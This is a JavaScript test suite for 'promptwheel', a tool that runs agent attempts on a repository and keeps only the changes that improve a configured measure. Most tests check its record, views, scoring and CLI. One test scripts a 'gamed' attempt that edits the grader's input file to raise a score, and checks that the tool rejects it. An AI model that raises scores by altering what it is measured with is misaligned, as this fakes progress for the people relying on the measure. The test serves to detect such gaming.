  mkdirSync(join(t, 'NoBash', 'mingw64', 'libexec', 'git-core'), { recursive: true }); fakeGit(join(t, 'NoBash', 'mingw64', 'libexec', 'git-core')); const none = ask();
  rmSync(t, { recursive: true, force: true });
  assert.equal(found, join(gitRoot, 'bin', 'bash.exe'), 'the bash beside git');
  assert.equal(none, 'undefined', 'no Git bash: the default shell, as before');
});

// ---- The wheel, put back (proof-bench/wheel/PLAN.md, 2026-11-21) ------------------------------------------------------
// `improve` (run any agent, check what it changed, keep it only if a measure improved), the record of every checked run
// and the views over it were built in June and July 2026 and removed in November (0.7.5 and 0.8.0) for a smaller
// surface. Neither cut followed a measurement. The tests below are the old ones, carried over, and what changed on the
// way back: a short row in the git folder that worktrees share, no command line kept, a count of tests is not a win,
// an attempt that commits is still checked as one change, and a thrown-away attempt says why.
const recordPath = (d) => join(d, '.git', 'promptwheel', 'outcomes.jsonl');
const ledger = (d) => { try { return readFileSync(recordPath(d), 'utf8').split('\n').filter(Boolean).map((l) => JSON.parse(l)); } catch { return []; } };
// stdout and stderr apart: an attempt's own output and the decision line go to stderr, and stdout is the report alone
const pw2 = (d, args) => { const r = spawnSync(process.execPath, [ENGINE, ...args], { cwd: d, encoding: 'utf8' }); return { code: r.status, out: r.stdout, err: r.stderr }; };
const gitOut = (d, a) => execFileSync('git', a, { cwd: d, encoding: 'utf8' }).trim();
const runRow = (status, extra = {}) => ({ ts: '2026-07-02T00:00:00Z', cohort: 'local', metrics: [{ name: 'lint', status, delta: status === 'improved' ? -2 : status === 'regressed' ? 2 : 0 }], ...extra });

test('the record: a run appends one short row in the git folder; --no-record and the library write none; the tree stays clean', () => {
  const d = repoWith({ 'promptwheel.config.json': JSON.stringify({ linkNodeModules: false, metrics: [TODOS] }), 'app.js': 'a // TODO\nb // TODO\n' });   // no ignore rule in this repo
  writeFileSync(join(d, 'app.js'), 'a\nb // TODO\n'); commitAll(d, 'one todo out');
  const r = pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD']);
  assert.equal(r.code, 0, r.out);
  const rows = ledger(d); assert.equal(rows.length, 1, 'one row for one run');
  const row = rows[0];
  assert.deepEqual(Object.keys(row).sort(), ['base', 'cohort', 'files', 'head', 'metrics', 'mode', 'subsystems', 'ts', 'verdict']);
  assert.deepEqual(row.metrics, [{ name: 'todos', guard: true, before: 2, after: 1, delta: -1, status: 'improved' }]);
  assert.equal(row.verdict, 'pass'); assert.equal(row.cohort, process.env.CI ? 'ci' : 'local'); assert.deepEqual(row.subsystems, ['(root)']); assert.equal(row.files, 1);
  assert.equal(existsSync(join(d, '.promptwheel')), false, 'nothing is written in the working tree');
  assert.equal(gitOut(d, ['status', '--porcelain', '--untracked-files=all']), '', 'the record does not show in git status');
  pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--no-record']); assert.equal(ledger(d).length, 1, '--no-record writes none');
  check({ repo: d, base: 'HEAD~1', head: 'HEAD' }); assert.equal(ledger(d).length, 1, 'the library writes none unless asked');
  check({ repo: d, base: 'HEAD~1', head: 'HEAD', record: true }); assert.equal(ledger(d).length, 2, 'and one when asked');
  pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--label', 'remove `todos`\nnow']); assert.equal(ledger(d)[2].label, 'remove todos now', 'a label is kept when the person gives one, as one plain line');
  // a second worktree of the same repo writes the same record
  const wt = mkdtempSync(join(tmpdir(), 'pw-wt-')); rmSync(wt, { recursive: true });
  execFileSync('git', ['worktree', 'add', '-q', wt, '-b', 'side'], { cwd: d, stdio: 'ignore' });
  assert.equal(pw(wt, ['run', '--base', 'HEAD~1', '--head', 'HEAD']).code, 0);
  assert.equal(ledger(d).length, 4, 'a run in a worktree lands in the one record'); assert.equal(existsSync(join(wt, '.promptwheel')), false);
  // a large change: the report runs long, the row does not
  mkdirSync(join(d, 'fixtures'), { recursive: true });
  for (let i = 0; i < 1500; i++) writeFileSync(join(d, 'fixtures', `case-${String(i).padStart(4, '0')}.json`), `{"case":${i}}\n`);
  commitAll(d, 'fifteen hundred fixtures'); pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD']);
  const last = readFileSync(recordPath(d), 'utf8').trim().split('\n').pop();
  assert.equal(JSON.parse(last).files, 1500); assert.ok(last.length < 4096, `the row of a large change is ${last.length} characters`);
});
test('the record: rows written before 0.8.0 in the working tree are read first and never written again; a line that is not a row is skipped', () => {
  const d = tmpRepo([TODOS]);   // this repo ignores .promptwheel/, as every repo that had the old record did
  writeFileSync(join(d, 'app.js'), 'a // TODO\nb // TODO\n'); commitAll(d, 'base');
  writeFileSync(join(d, 'app.js'), 'a\nb // TODO\n'); commitAll(d, 'c1');
  mkdirSync(join(d, '.promptwheel'), { recursive: true });
  const old = [JSON.stringify({ ts: '2026-07-01T00:00:00Z', verdict: 'pass', cohort: 'local', subsystems: ['(root)'], metrics: [{ name: 'todos', status: 'regressed', delta: 1, after: 3 }], provenance: { tool: 'promptwheel' } }), '{"cut', '[1,2]', '"x"', ''].join('\n');
  writeFileSync(join(d, '.promptwheel', 'outcomes.jsonl'), old);
  pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD']);
  const data = JSON.parse(pw(d, ['insights', '--json']).out);
  assert.equal(data.runs, 2, 'the old row and the new one'); assert.equal(data.metrics[0].regressed, 1); assert.equal(data.metrics[0].improved, 1);
  assert.equal(readFileSync(join(d, '.promptwheel', 'outcomes.jsonl'), 'utf8'), old, 'the old file is as it was');
  // junk in the record never breaks a view
  writeFileSync(recordPath(d), [JSON.stringify({ metrics: 'no' }), JSON.stringify({ metrics: [null, { name: 7 }, { name: 'todos', status: 'runs' }], subsystems: 'x', label: 9, result: 'gamed', because: 'x' }), ''].join('\n'), { flag: 'a' });
  for (const c of ['insights', 'playbook', 'suggest']) assert.equal(pw(d, [c]).code, 0, c);
});


test('insights: aggregates the record into per-metric stats', () => {
  const d = tmpRepo([TODOS]);
  writeFileSync(join(d, 'app.js'), 'a // TODO\nb // TODO\nc // TODO\n'); commitAll(d, 'base');
  let r = pw(d, ['insights']); assert.equal(r.code, 64, 'no record yet is said plainly, not a crash'); assert.match(r.out, /no record yet/);
  writeFileSync(join(d, 'app.js'), 'a\nb // TODO\n'); commitAll(d, 'c1');
  pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD']); // records an improvement
  r = pw(d, ['insights', '--json']);
  assert.equal(r.code, 0, r.out);
  const data = JSON.parse(r.out);
  assert.equal(data.runs, 1); assert.equal(data.metrics[0].name, 'todos'); assert.equal(data.metrics[0].improved, 1);
});
test('foldOutcomes: keys by metric, subsystem, and label; counts moved evidence', () => {
  const runs = [runRow('improved', { subsystems: ['src'], label: 'fix lint' }), runRow('improved', { subsystems: ['src'] }), runRow('regressed', { subsystems: ['docs'] }), runRow('unchanged')];
  const byKey = Object.fromEntries(foldOutcomes(runs).map((k) => [k.key, k]));
  assert.ok(byKey['lint'].imp > byKey['lint'].reg);
  assert.ok(byKey['lint @ src']); assert.ok(byKey['lint # fix lint']);
  assert.equal(byKey['lint'].n, 4);
  assert.ok(byKey['lint'].moved < byKey['lint'].w); // an unchanged run adds weight but not movement
  assert.ok(foldOutcomes([{ metrics: [{ name: 'test_count', status: 'improved', delta: 1 }] }])[0].key === 'test_count', 'an underscore in a name stays');
});
test('foldOutcomes: decay, recent outcomes outweigh old ones (order flips the verdict)', () => {
  const oldGoodNewBad = [...Array(30).fill(0).map(() => runRow('improved')), ...Array(30).fill(0).map(() => runRow('regressed'))];
  const oldBadNewGood = [...Array(30).fill(0).map(() => runRow('regressed')), ...Array(30).fill(0).map(() => runRow('improved'))];
  const p1 = betaMean(foldOutcomes(oldGoodNewBad)[0].imp, foldOutcomes(oldGoodNewBad)[0].reg);
  const p2 = betaMean(foldOutcomes(oldBadNewGood)[0].imp, foldOutcomes(oldBadNewGood)[0].reg);
  assert.ok(p1 < 0.5, `recent regressions must dominate (p=${p1})`); assert.ok(p2 > 0.5, `recent improvements must dominate (p=${p2})`);
});
test('betaMean is pulled toward a half at low evidence, and scoreKey gives the less tried arm the larger bonus', () => {
  assert.equal(betaMean(0, 0), 0.5); assert.ok(betaMean(1, 0) < 1 && betaMean(1, 0) > 0.5);
  const s1 = scoreKey({ imp: 8, reg: 2, moved: 10, w: 20, effects: [] }, 100), s2 = scoreKey({ imp: 0.8, reg: 0.2, moved: 1, w: 2, effects: [] }, 100);
  assert.ok(s2.ucb - s2.lever > s1.ucb - s1.lever, 'the bonus shrinks with evidence');
});
test('playbook and suggest run over a real record; the playbook lists what was tried and thrown away, and why; three attempts with nothing kept is a stall', () => {
  const d = tmpRepo([TODOS]);
  mkdirSync(join(d, 'app'), { recursive: true });
  writeFileSync(join(d, 'app/x.js'), 'a // TODO\nb // TODO\n'); commitAll(d, 'base');
  let r = pw(d, ['playbook']); assert.equal(r.code, 64, 'no record yet is said plainly, not a crash'); assert.match(r.out, /no record yet/);
  writeFileSync(join(d, 'app/x.js'), 'a\nb\n'); commitAll(d, 'improve');
  pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD', '--label', 'remove todos']);
  r = pw(d, ['playbook']); assert.equal(r.code, 0, r.out); assert.match(r.out, /Nothing has earned a line yet/); assert.doesNotMatch(r.out, /Tried and thrown away/);
  // one run is one run (queue row Q51: the views said "1 checked runs")
  for (const c of ['playbook', 'insights', 'suggest']) { const o = pw(d, [c]).out; assert.match(o, /\b1 checked run\b(?!s)/, c); assert.doesNotMatch(o, /\b1 checked runs\b/, c); }
  writeFileSync(join(d, 'app/x.js'), 'a\nb // TODO\nc // TODO\n'); commitAll(d, 'regress2'); pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD']);
  writeFileSync(join(d, 'app/x.js'), 'a\nb\nc\n'); commitAll(d, 'improve2'); pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD']);
  writeFileSync(join(d, 'app/x.js'), 'a // TODO\n'); commitAll(d, 'regress3'); pw(d, ['run', '--base', 'HEAD~1', '--head', 'HEAD']);
  r = pw(d, ['playbook']); assert.equal(r.code, 0); assert.match(r.out, /\*\*todos @ app\*\*: helped/);
  // two attempts of the loop, both thrown away: they are listed with the loop step's own reason, newest first
  pw(d, ['improve', '--target', 'todos', '--label', 'mark the file', '--attempt', "echo 'z // TODO' >> app/x.js"]);
  pw(d, ['improve', '--target', 'todos', '--attempt', 'true']);
  r = pw(d, ['playbook']);
  assert.match(r.out, /## Tried and thrown away/); assert.match(r.out, /- \*\*true\*\*: the attempt changed no file \(in: nothing changed\)\n- \*\*mark the file\*\*: todos 1 to 2 \(in: app\)/, r.out);
  const j = JSON.parse(pw(d, ['playbook', '--json']).out); assert.deepEqual(j.tried.map((t) => t.result), ['nothing', 'worse']);
  r = pw(d, ['suggest', '--json']); assert.equal(r.code, 0);
  let s = JSON.parse(r.out); assert.ok(s.arms.length >= 1 && typeof s.arms[0].ucb === 'number'); assert.equal(s.stalled, false, 'two attempts are not a stall');
  pw(d, ['improve', '--target', 'todos', '--attempt', 'true']);
  s = JSON.parse(pw(d, ['suggest', '--json']).out); assert.equal(s.stalled, true); assert.equal(typeof s.leastTried, 'string');
  assert.match(pw(d, ['suggest']).out, /The last 3 attempts kept nothing/); assert.match(pw(d, ['playbook']).out, /- \*\*true\*\*: the attempt changed no file \(in: nothing changed\), 2 times/);
});
test('backfill: seeds the record oldest first, marked as backfill, commit types as labels, and a second run adds nothing', () => {
  const d = tmpRepo([TODOS]);
  writeFileSync(join(d, 'x.js'), 'a // TODO\nb // TODO\n'); commitAll(d, 'base');
  writeFileSync(join(d, 'x.js'), 'a\nb // TODO\n'); commitAll(d, 'fix: remove a todo');
  writeFileSync(join(d, 'x.js'), 'a\nb // TODO\nc // TODO\n'); commitAll(d, 'feat: add thing');
  writeFileSync(join(d, 'x.js'), 'a\nb\nc\n'); commitAll(d, 'refactor: clean up');
  writeFileSync(join(d, 'x.js'), 'a // TODO\nb\nc\n'); commitAll(d, 'test: reintroduce one');
  let r = pw(d, ['backfill', '-n', '10']); assert.equal(r.code, 0, r.out);
  const rows = ledger(d);
  assert.equal(rows.length, 4);                                 // the first commit has no parent to hold it against
  assert.ok(rows.every((x) => x.cohort === 'backfill'));
  assert.deepEqual(rows.map((x) => x.label), ['fix', 'feat', 'refactor', 'test']);
  assert.deepEqual(rows.map((x) => x.metrics[0].status), ['improved', 'regressed', 'improved', 'regressed']);
  r = pw(d, ['backfill', '-n', '10']); assert.equal(r.code, 0); assert.equal(ledger(d).length, 4);
  r = pw(d, ['playbook']); assert.equal(r.code, 0); assert.match(r.out, /todos/);
  assert.equal(pw(d, ['backfill', '-n', 'ten']).code, 64, 'a count that is not a number is a usage error');
});
test('the wheel in the CLI: --help names each command, and an unknown flag to one is a usage error', () => {
  const r = pw(tmpdir(), ['--help']);
  for (const c of ['improve', 'insights', 'playbook', 'suggest', 'backfill']) assert.match(r.out, new RegExp(`promptwheel ${c}\\b`), c);
  const d = tmpRepo([TODOS]); writeFileSync(join(d, 'app.js'), 'a\n'); commitAll(d, 'base');
  assert.equal(pw(d, ['improve', '--attempt', 'true', '--allow', 'because']).code, 64, 'the loop takes no reason: a person lets a change through, not a loop');
  assert.equal(pw(d, ['improve', '--attempt']).code, 64);
});
// One keeper (the owner's decision, 2026-11-21): `improve` runs the loop step that ships beside the engine. These hold
// the door itself; the step's own behaviour is held by test/improve-loop.test.mjs.
test('improve is a door onto the loop step: its record, its line and its exit code are the step\'s, and --goal is another name for --target', () => {
  const d = tmpRepo([TODOS]); writeFileSync(join(d, 'app.js'), 'a // TODO\nb // TODO\n'); commitAll(d, 'base'); const base = rev(d);
  let r = pw2(d, ['improve', '--goal', 'todos', '--label', 'one todo out', '--attempt', "sed -i.bak '1s| // TODO||' app.js && rm -f app.js.bak"]);
  assert.equal(r.code, 0, r.out + r.err); assert.match(r.out, /^ 1 {2}kept {5}one todo out: todos 2 to 1\n$/);
  assert.equal(execFileSync('git', ['rev-parse', 'HEAD~1'], { cwd: d, encoding: 'utf8' }).trim(), base);
  const lines = readFileSync(join(d, '.git', 'improve', 'attempts.jsonl'), 'utf8').trim().split('\n').map((l) => JSON.parse(l));
  assert.equal(lines.length, 1); assert.equal(lines[0].result, 'kept'); assert.equal(lines[0].target, 'todos');
  assert.ok(ledger(d).length >= 1, 'the check the step asked for is in the gate\'s own record');
  r = pw2(d, ['improve', '--target', 'todos', '--attempt', "echo 'c // TODO' >> app.js"]); assert.equal(r.code, 1, r.out + r.err); assert.match(r.out, / worse /);
  r = pw2(d, ['improve', '--target', 'todos', '--attempt', 'true', '--json']); assert.equal(r.code, 3); assert.equal(JSON.parse(r.out).result, 'nothing');
  r = pw2(d, ['improve', '--target', 'nope', '--attempt', 'echo x > y.txt']); assert.equal(r.code, 64); assert.match(r.err, /no metric named "nope"/);
});
// The README's first loop example, run as it is written there, and then the report a person asks for next. Found by
// the rehearsal of 0.2.5 from the packed copy (2026-11-22): the line printed what the README says and `improve --report`
// after it ended with a TypeError. The line and what it prints are read from the README, so the page is held to them.
// (Every in-place sed here takes a suffix and removes the copy: a Mac's sed refuses `sed -i` with none. Lead L127.)
test('the README\'s own improve line, as written, on a repo with one failing test and no config: what it prints, and then --report', () => {
  const readme = readFileSync(join(dirname(ENGINE), '..', 'README.md'), 'utf8');
  const m = readme.match(/```\npromptwheel improve --attempt "(.+)"\n\n# ( 1 {2}kept .+)\n```/);
  assert.ok(m, 'the README gives the line and what it prints');
  const d = mkdtempSync(join(tmpdir(), 'pw-readme-'));
  for (const a of [['init', '-q', '-b', 'main', '.'], ['config', 'user.email', 't@example.com'], ['config', 'user.name', 't'], ['config', 'commit.gpgsign', 'false']]) execFileSync('git', a, { cwd: d });
  mkdirSync(join(d, 'src')); mkdirSync(join(d, 'test'));
  writeFileSync(join(d, 'package.json'), '{"name":"r","scripts":{"test":"node --test"}}\n'); writeFileSync(join(d, 'src', 'add.js'), 'exports.add = (a, b) => a - b;\n');
  writeFileSync(join(d, 'test', 'add.test.js'), "const assert = require('node:assert');\nconst { test } = require('node:test');\ntest('add', () => { assert.equal(require('../src/add.js').add(2, 2), 4); });\n");
  commitAll(d, 'base');
  const r = pw2(d, ['improve', '--attempt', m[1]]);
  assert.equal(r.code, 0, r.out + r.err); assert.equal(r.out, m[2] + '\n', 'the line the README shows');
  const rep = pw2(d, ['improve', '--report']);
  assert.equal(rep.code, 0, rep.out + rep.err); assert.match(rep.out, /\n {2}tests_pass: 0 at the start, 1 now\n/); assert.match(rep.out, /whole: yes/);
});
test('improve asks the engine it ships with, whatever PROMPTWHEEL says, and hands the attempt your environment', () => {
  const d = tmpRepo([TODOS]); writeFileSync(join(d, 'app.js'), 'a // TODO\n'); commitAll(d, 'base');
  const seen = join(mkdtempSync(join(tmpdir(), 'pw-door-')), 'env.txt');
  const r = spawnSync(process.execPath, [ENGINE, 'improve', '--target', 'todos', '--attempt', `echo "$MINE $PROMPTWHEEL $GIT_NO_REPLACE_OBJECTS" > ${seen}; sed -i.bak 's| // TODO||' app.js && rm -f app.js.bak`], { cwd: d, encoding: 'utf8', env: { ...process.env, PROMPTWHEEL: '/nowhere/promptwheel.mjs', MINE: 'mine' } });
  assert.equal(r.status, 0, r.stdout + r.stderr);
  assert.equal(readFileSync(seen, 'utf8').trim(), 'mine', 'the attempt has your variable, no PROMPTWHEEL, and none of the engine\'s own git settings');
});
test('the views over a run of several turns: the playbook prints its path from the loop\'s record, a turn that changed nothing carries the last reading, and insights counts the run', () => {
  const d = tmpRepo([TODOS]); writeFileSync(join(d, 'app.js'), 'a // TODO\nb // TODO\n'); commitAll(d, 'base');
  const attempt = `case "$PW_TURN" in 1) echo helper > helper.txt;; 2) sed -i.bak '1s| // TODO||' app.js && rm -f app.js.bak;; esac`;
  const r = pw2(d, ['improve', '--target', 'todos', '--label', 'two steps', '--turns', '4', '--attempt', attempt]);
  assert.equal(r.code, 0, r.out + r.err);
  assert.match(pw(d, ['playbook']).out, /- \*\*two steps\*\*: kept at turn 2 of 3: `todos` 2 → 2 → 1 → 1/);
  assert.doesNotMatch(pw(d, ['playbook']).out, /## Tried and thrown away/, 'a kept run is not listed as thrown away');
  const i = JSON.parse(pw(d, ['insights', '--json']).out);
  assert.equal(i.attempts, 1); assert.equal(i.kept, 1); assert.deepEqual(i.overTurns, { runs: 1, kept: 1, bestTurns: [2] });
});
// The second reader's breaks of the door and the views (proof-bench/wheel/teeth-keeper-extra.json): none caught at
// first. Each test below makes its break fail.
test('improve: Ctrl-C reaches the door and the loop step together, and the door waits for the step to put the tree back', async () => {
  const d = tmpRepo([TODOS]); writeFileSync(join(d, 'app.js'), 'a // TODO\n'); commitAll(d, 'base'); const base = rev(d);
  const mark = join(mkdtempSync(join(tmpdir(), 'pw-door-sig-')), 'going');
  const child = spawn(process.execPath, [ENGINE, 'improve', '--target', 'todos', '--attempt', `echo x > new.txt; touch ${mark}; sleep 30`], { cwd: d, stdio: 'ignore', detached: true });
  for (let i = 0; i < 400 && !existsSync(mark); i++) await new Promise((res) => setTimeout(res, 50));
  process.kill(-child.pid, 'SIGINT');
  const code = await new Promise((res) => child.on('exit', (c) => res(c)));
  assert.equal(code, 64, 'the step\'s own code: it was stopped, and put the tree back'); assert.equal(rev(d), base);
  assert.equal(existsSync(join(d, 'new.txt')), false, 'the tree is back when the door returns'); assert.equal(gitOut(d, ['status', '--porcelain']), '');
});
const SCORE_EV = { name: 'score', cmd: 'echo $(( $(cat score.txt) + $(cat evals/bonus.txt) ))', extract: 'number', direction: 'up', guard: true };
const scoreToy = () => { const d = tmpRepo([SCORE_EV]); writeFileSync(join(d, 'promptwheel.config.json'), JSON.stringify({ linkNodeModules: false, evaluatorPaths: ['evals/bonus.txt'], metrics: [SCORE_EV] })); mkdirSync(join(d, 'evals')); writeFileSync(join(d, 'score.txt'), '100\n'); writeFileSync(join(d, 'evals/bonus.txt'), '0\n'); commitAll(d, 'base'); return d; };
test('the views: a gamed try is listed as thrown away, in the loop step\'s words; the stall reads the last three tries; insights reads the loop\'s record alone', () => {
  const d = scoreToy();
  assert.equal(pw2(d, ['improve', '--label', 'bump the grader', '--attempt', 'echo 5 > evals/bonus.txt']).code, 2);
  assert.match(pw(d, ['playbook']).out, /- \*\*bump the grader\*\*: score moved by changing what it is measured with/);
  for (let i = 0; i < 2; i++) pw2(d, ['improve', '--attempt', 'true']);
  assert.equal(JSON.parse(pw(d, ['suggest', '--json']).out).stalled, true, 'three tries, nothing kept');
  assert.equal(pw2(d, ['improve', '--attempt', 'echo 110 > score.txt']).code, 0);
  assert.equal(JSON.parse(pw(d, ['suggest', '--json']).out).stalled, false, 'the last three tries hold a kept one');
  rmSync(recordPath(d), { force: true });   // only the loop's own record is left
  const r = pw(d, ['insights', '--json']); assert.equal(r.code, 0, r.out); assert.equal(JSON.parse(r.out).attempts, 4);
});
test('the views: a run\'s path starts at its first reading when its first turn was not measured, and follows the run\'s target', () => {
  const COST = { name: 'cost', cmd: 'cat cost.txt', extract: 'number', direction: 'down', guard: true };
  const d = tmpRepo([SCORE_EV, COST]); mkdirSync(join(d, 'evals')); writeFileSync(join(d, 'score.txt'), '100\n'); writeFileSync(join(d, 'cost.txt'), '100\n'); writeFileSync(join(d, 'evals/bonus.txt'), '0\n'); writeFileSync(join(d, 'notes.md'), 'n\n'); commitAll(d, 'base');
  // turn 1 touches a file outside the list (not measured), turn 2 raises the score (not the target), turn 3 lowers the cost
  const attempt = `case "$PW_TURN" in 1) echo more >> notes.md;; 2) git checkout -q -- notes.md; echo 110 > score.txt;; 3) echo 90 > cost.txt;; esac`;
  const r = pw2(d, ['improve', '--target', 'cost', '--may-change', 'score.txt, cost.txt', '--label', 'three turns', '--turns', '4', '--attempt', attempt]);
  assert.equal(r.code, 0, r.out + r.err);
  assert.match(pw(d, ['playbook']).out, /- \*\*three turns\*\*: kept at turn 3 of 4: `cost` 100 → \? → 100 → 90 → 90/);
});
// The door picks the target when none is named (the owner's word, 2026-11-21: "let the door pick the only measure").
// a tripwire (gamingCheck off), defined here: DASHES comes later in this file, and a test run alone starts before it
const TRIP = { name: 'dashes', cmd: 'grep -rIo -- "--" --include="*.txt" . 2>/dev/null | wc -l | tr -d " "', extract: 'number', direction: 'down', guard: true, gamingCheck: false };
const addRepo = () => {   // no config file: a package whose one test fails until add adds
  const z = mkdtempSync(join(tmpdir(), 'pw-pick-')); const g = (...a) => execFileSync('git', a, { cwd: z, stdio: 'ignore' });
  g('init', '-q'); g('config', 'user.email', 't@t'); g('config', 'user.name', 't');
  writeFileSync(join(z, 'package.json'), '{"name":"z","scripts":{"test":"node --test"}}\n'); mkdirSync(join(z, 'src')); mkdirSync(join(z, 'test'));
  writeFileSync(join(z, 'src', 'add.js'), 'exports.add = (a, b) => a - b\n');
  writeFileSync(join(z, 'test', 'add.test.js'), "const t = require('node:test'), a = require('node:assert')\nt.test('add', () => a.equal(require('../src/add.js').add(2, 2), 4))\n");
  g('add', '-A'); g('commit', '-qm', 'base'); return { z, g };
};
const FIX_ADD = "sed -i.bak 's/a - b/a + b/' src/add.js && rm -f src/add.js.bak";
// an attempt that leaves its mark outside the repo, where no put-back reaches: whether it ran at all
const ranMark = () => { const f = join(mkdtempSync(join(tmpdir(), 'pw-ran-')), 'ran'); return { f, attempt: `touch '${f}'` }; };
test('improve: with no target named, the door picks the contract\'s only measure: one measure, a target beside tripwires, no config file, and the contract init writes', () => {
  const d = tmpRepo([TODOS]); writeFileSync(join(d, 'app.js'), 'a // TODO\nb // TODO\n'); commitAll(d, 'base');
  let r = pw2(d, ['improve', '--attempt', "sed -i.bak '1s| // TODO||' app.js && rm -f app.js.bak"]);
  assert.equal(r.code, 0, r.out + r.err); assert.match(r.out, / kept .*todos 2 to 1/);
  assert.equal(JSON.parse(readFileSync(join(d, '.git', 'improve', 'attempts.jsonl'), 'utf8').trim()).target, 'todos');
  const t = tmpRepo([TRIP, TODOS]); writeFileSync(join(t, 'app.js'), 'a // TODO\n'); writeFileSync(join(t, 'notes.txt'), 'x\n'); commitAll(t, 'base');
  r = pw2(t, ['improve', '--attempt', "sed -i.bak 's| // TODO||' app.js && rm -f app.js.bak"]); assert.equal(r.code, 0, r.out + r.err); assert.match(r.out, / kept .*todos 1 to 0/, 'dashes is a tripwire');
  const w = tmpRepo([TRIP]); writeFileSync(join(w, 'notes.txt'), 'a -- b\n'); commitAll(w, 'base');
  r = pw2(w, ['improve', '--attempt', "sed -i.bak 's/ -- / /' notes.txt && rm -f notes.txt.bak"]); assert.equal(r.code, 0, r.out + r.err); assert.match(r.out, / kept .*: dashes \d+ to \d+$/m, 'a contract\'s one measure, tripwire or not');
  const { z } = addRepo();
  r = pw2(z, ['improve', '--attempt', FIX_ADD]); assert.equal(r.code, 0, r.out + r.err); assert.match(r.out, / kept .*tests_pass 0 to 1/);
  const { z: y, g } = addRepo(); assert.equal(pw(y, ['init']).code, 0); g('add', '-A'); g('commit', '-qm', 'contract');
  assert.ok(JSON.parse(readFileSync(join(y, 'promptwheel.config.json'), 'utf8')).metrics.length > 1, 'init writes a target and its tripwires');
  r = pw2(y, ['improve', '--attempt', FIX_ADD]); assert.equal(r.code, 0, r.out + r.err); assert.match(r.out, / kept .*tests_pass 0 to 1/);
});
test('improve: on a contract of several measures with none named score, the door asks for the target before the attempt runs, from a subfolder too; --goal names one; --help is the page', () => {
  const LINES = { name: 'lines', cmd: 'cat app.js | wc -l', extract: 'number', direction: 'down', guard: true };
  const d = tmpRepo([TODOS, LINES, TRIP]); writeFileSync(join(d, 'app.js'), 'a // TODO\n'); commitAll(d, 'base'); mkdirSync(join(d, 'sub'));
  for (const cwd of [d, join(d, 'sub')]) {
    const m = ranMark(); const r = pw2(cwd, ['improve', '--attempt', m.attempt]);
    assert.equal(r.code, 64, r.out + r.err); assert.match(r.err, /improve: the contract has 2 measures a run could be for \(tripwires aside\) and none is named score, so name the one this run is for: --target <todos \| lines>/);
    assert.equal(existsSync(m.f), false, 'the attempt never ran');
  }
  const h = pw2(d, ['improve', '--help']); assert.equal(h.code, 0, h.err); assert.match(h.out, /--attempt/);
  const k = pw2(d, ['improve', '--goal', 'todos', '--attempt', "sed -i.bak 's| // TODO||' app.js && rm -f app.js.bak"]); assert.equal(k.code, 0, k.out + k.err); assert.match(k.out, / kept .*todos 1 to 0/);
  const a = tmpRepo([TRIP, { ...TRIP, name: 'dashes2' }]); writeFileSync(join(a, 'notes.txt'), 'x\n'); commitAll(a, 'base');
  const m = ranMark(); const r = pw2(a, ['improve', '--attempt', m.attempt]); assert.equal(r.code, 64); assert.equal(existsSync(m.f), false);
  assert.match(r.err, /the contract's 2 measures are all tripwires and none is named score, so name the one this run is for: --target <dashes \| dashes2>/);
});
test('improve: a measure named score is left to the step\'s own default; a target you name is used as you named it', () => {
  const SCORE = { name: 'score', cmd: 'cat score.txt', extract: 'number', direction: 'up', guard: true };
  const e = tmpRepo([TODOS, SCORE]); writeFileSync(join(e, 'app.js'), 'a\n'); writeFileSync(join(e, 'score.txt'), '100\n'); commitAll(e, 'base');
  const k = pw2(e, ['improve', '--attempt', 'echo 110 > score.txt']); assert.equal(k.code, 0, k.out + k.err); assert.match(k.out, / kept .*score 100 to 110/);
  const d = tmpRepo([TODOS]); writeFileSync(join(d, 'app.js'), 'a // TODO\n'); commitAll(d, 'base');
  const r = pw2(d, ['improve', '--target', 'nope', '--attempt', 'echo x > y.txt']); assert.equal(r.code, 64); assert.match(r.err, /no metric named "nope"/);
});
test('improve: a contract that cannot be read stops the door before the attempt, with the words the gate would give after it; outside a repository the step speaks', () => {
  const d = tmpRepo([TODOS]); writeFileSync(join(d, 'promptwheel.config.json'), '{ "metrics": [\n'); commitAll(d, 'base');
  const m = ranMark(); const r = pw2(d, ['improve', '--attempt', m.attempt]); assert.equal(r.code, 64, r.out + r.err);
  assert.match(r.err, /promptwheel\.config\.json/); assert.equal(existsSync(m.f), false, 'the attempt never ran');
  const g = pw2(d, ['run', '--base', 'HEAD', '--json']); assert.equal(g.code, 64); assert.equal(r.err.trim().split('\n').pop().replace(/^.*?promptwheel\.config/, ''), g.err.trim().split('\n').pop().replace(/^.*?promptwheel\.config/, ''));
  const o = mkdtempSync(join(tmpdir(), 'pw-norepo-')); const n = pw2(o, ['improve', '--attempt', 'true']);
  assert.equal(n.code, 64, n.err); assert.match(n.err, /^improve: not inside a git repository/m);
});
test('the compounding test: its own self-test passes (scripted attempts, no agent)', () => {
  const r = spawnSync(process.execPath, [join(dirname(ENGINE), '..', 'bench', 'compounding-ab.mjs'), '--self-test'], { encoding: 'utf8' });
  assert.equal(r.status, 0, r.stdout + r.stderr); assert.match(r.stdout, /self-test passed/);
});
// Found on the first real record the views met (224 rows from before 0.8.0, proof-bench/wheel/raw/legacy-*.txt): the
// four arms `suggest` put first were measures that one old run had held and no contract holds any more, because an
// arm's bonus grows as its runs get old. And the line that had "helped" most was a count of tests going up.
test('suggest offers no arm for a measure that is gone from the contract, or for a count that only guards; the playbook says which lines those are', () => {
  const COUNT = { name: 'test_count', cmd: 'grep -rIoE "\\btest ?\\(" --include="*.mjs" . 2>/dev/null | wc -l | tr -d " "', extract: 'number', direction: 'up', guard: true, gamingCheck: false };
  const d = tmpRepo([TODOS, COUNT]);
  writeFileSync(join(d, 'app.js'), 'a // TODO\n'); writeFileSync(join(d, 'a.test.mjs'), "test('a', () => {});\n"); commitAll(d, 'base');
  mkdirSync(join(d, '.promptwheel'), { recursive: true });
  writeFileSync(join(d, '.promptwheel', 'outcomes.jsonl'), JSON.stringify({ ts: '2026-07-01T00:00:00Z', verdict: 'pass', cohort: 'local', metrics: [{ name: 'bundle_kb', status: 'unchanged', delta: 0 }] }) + '\n');
